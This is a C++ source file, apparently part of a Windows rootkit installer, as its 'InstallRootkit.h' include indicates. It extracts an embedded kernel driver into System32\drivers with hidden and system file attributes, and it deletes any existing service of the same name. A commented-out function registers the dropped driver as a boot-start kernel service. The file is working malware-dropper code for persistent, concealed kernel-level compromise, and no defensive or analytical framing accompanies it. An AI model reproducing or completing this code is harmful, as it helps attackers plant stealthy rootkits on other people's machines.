#include "InstallRootkit.h"
#include "Util.h"
// If it is in resource.h, include it here.
#include "resource.h"


// ------------------------------------------------------------
// Get %SystemRoot%\System32\drivers\<driverName>.sys
// ------------------------------------------------------------

static bool GetDriverPath(
    const wchar_t* driverName,
    std::wstring& path)
{
    wchar_t windowsDir[MAX_PATH] = {};

    UINT len = GetWindowsDirectoryW(
        windowsDir,
        ARRAYSIZE(windowsDir));

    if (len == 0 || len >= ARRAYSIZE(windowsDir))
        return false;

    path = windowsDir;
    path += L"\\System32\\drivers\\";
    path += driverName;
    path += L".sys";

    return true;
}


// ------------------------------------------------------------
// Extract embedded SYS resource
// ------------------------------------------------------------

static bool ExtractDriverResource(
    HINSTANCE hInstance,
    int resourceId,
    const std::wstring& outputPath)
{
    HRSRC hResource = FindResourceW(
        hInstance,
        MAKEINTRESOURCEW(resourceId),
        L"SYS");

    if (!hResource)
        return false;

    HGLOBAL hLoadedResource =
        LoadResource(hInstance, hResource);

    if (!hLoadedResource)
        return false;

    DWORD resourceSize =
        SizeofResource(hInstance, hResource);

    if (resourceSize == 0)
        return false;

    void* resourceData =
        LockResource(hLoadedResource);

    if (!resourceData)
        return false;

    HANDLE hFile = CreateFileW(
        outputPath.c_str(),
        GENERIC_WRITE,
        0,
        nullptr,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_SYSTEM | FILE_ATTRIBUTE_HIDDEN,
        nullptr);

    if (hFile == INVALID_HANDLE_VALUE)
        return false;

    DWORD written = 0;

    BOOL ok = WriteFile(
        hFile,
        resourceData,
        resourceSize,
        &written,
        nullptr);

    CloseHandle(hFile);

    if (!ok || written != resourceSize)
    {
        DeleteFileW(outputPath.c_str());
        return false;
    }

    return true;
}


// ------------------------------------------------------------
// Delete existing driver service if present
// ------------------------------------------------------------

bool DeleteExistingDriverService(
    SC_HANDLE hSCM,
    const wchar_t* driverName)
{
    SC_HANDLE hService = OpenServiceW(
        hSCM,
        driverName,
        DELETE |
        SERVICE_QUERY_STATUS);

    if (!hService)
    {
        DWORD error = GetLastError();

        // Service doesn't exist -- that's fine.
        if (error == ERROR_SERVICE_DOES_NOT_EXIST)
            return true;

        return false;
    }

    SERVICE_STATUS status = {};

    if (QueryServiceStatus(
        hService,
        &status))
    {
        //
        // A boot-start driver normally isn't running while
        // you're installing it, but handle the case anyway.
        //

        if (status.dwCurrentState != SERVICE_STOPPED)
        {
            CloseServiceHandle(hService);

            //
            // Re-open with stop access.
            //

            hService = OpenServiceW(
                hSCM,
                driverName,
                DELETE |
                SERVICE_STOP);

            if (!hService)
                return false;

            ControlService(
                hService,
                SERVICE_CONTROL_STOP,
                &status);
        }
    }

    BOOL deleted = DeleteService(hService);

    DWORD error = deleted
        ? ERROR_SUCCESS
        : GetLastError();

    CloseServiceHandle(hService);

    //
    // ERROR_SERVICE_MARKED_FOR_DELETE is effectively success
    // for our purposes.
    //

    if (!deleted &&
        error != ERROR_SERVICE_MARKED_FOR_DELETE)
    {
        return false;
    }

    return true;
}


// ------------------------------------------------------------
// Install embedded driver as BOOT_START kernel driver
// ------------------------------------------------------------

//bool InstallEmbeddedBootDriver(
//    HINSTANCE hInstance,
//    const wchar_t* driverName)
//{
//    if (!hInstance || !driverName || !driverName[0])
//        return false;
//
//    //
//    // Build:
//    //
//    // %SystemRoot%\System32\drivers\<name>.sys
//    //
//
//    std::wstring driverPath;
//
//    if (!GetDriverPath(
//        driverName,
//        driverPath))
//    {
//        return false;
//    }
//    WCHAR DriverSystemPath[MAX_PATH] = { 0 };
//    LPCWSTR SystemDriversDir = L"C:\\Windows\\System32\\drivers";
//
//    if (!ExtractResourceToFolder(IDR_SYS2, SystemDriversDir, (std::wstring(driverName) + L".sys").c_str(), DriverSystemPath))
//    {
//        //MessageBoxA(NULL, "Failed to extract target driver to System32 drivers folder.", "Error", MB_OK | MB_ICONERROR);
//        // Clean up first file if second extraction fails
//        return false;
//    }
//    else {
//		std::string fileName = std::string(std::wstring(driverName).begin(), std::wstring(driverName).end()) + ".sys";
//		std::string msg = "Extracted target driver to System32 drivers folder: " + fileName;
//		MessageBoxA(NULL, msg.c_str(), "Info", MB_OK | MB_ICONINFORMATION);
//    }
//    //
//    // Open Service Control Manager.
//    //
//
//    SC_HANDLE hSCM = OpenSCManagerW(
//        nullptr,
//        nullptr,
//        SC_MANAGER_CONNECT |
//        SC_MANAGER_CREATE_SERVICE);
//
//    if (!hSCM)
//    {
//        DeleteFileW(driverPath.c_str());
//        return false;
//    }
//
//    //
//    // Remove previous service if present.
//    //
//
//    if (!DeleteExistingDriverService(
//        hSCM,
//        driverName))
//    {
//        CloseServiceHandle(hSCM);
//        DeleteFileW(driverPath.c_str());
//        return false;
//    }
//
//    //
//    // Create boot-start kernel driver service.
//    //
//
//    //
//    // SERVICE_BOOT_START == 0
//    //
//    // SERVICE_KERNEL_DRIVER == 1
//    //
//
//    SC_HANDLE hService = CreateServiceW(
//        hSCM,
//        driverName,                         // Service name
//        driverName,                         // Display name
//        SERVICE_START |
//        SERVICE_STOP |
//        SERVICE_QUERY_STATUS,
//        SERVICE_KERNEL_DRIVER,
//        SERVICE_BOOT_START,
//        SERVICE_ERROR_NORMAL,
//        driverPath.c_str(),
//        nullptr,                            // Load-order group
//        nullptr,                            // Tag
//        nullptr,                            // Dependencies
//        nullptr,                            // Account
//        nullptr);                           // Password
//
//    if (!hService)
//    {
//        CloseServiceHandle(hSCM);
//        DeleteFileW(driverPath.c_str());
//        return false;
//    }
//
//    CloseServiceHandle(hService);
//    CloseServiceHandle(hSCM);
//
//    return true;
//}

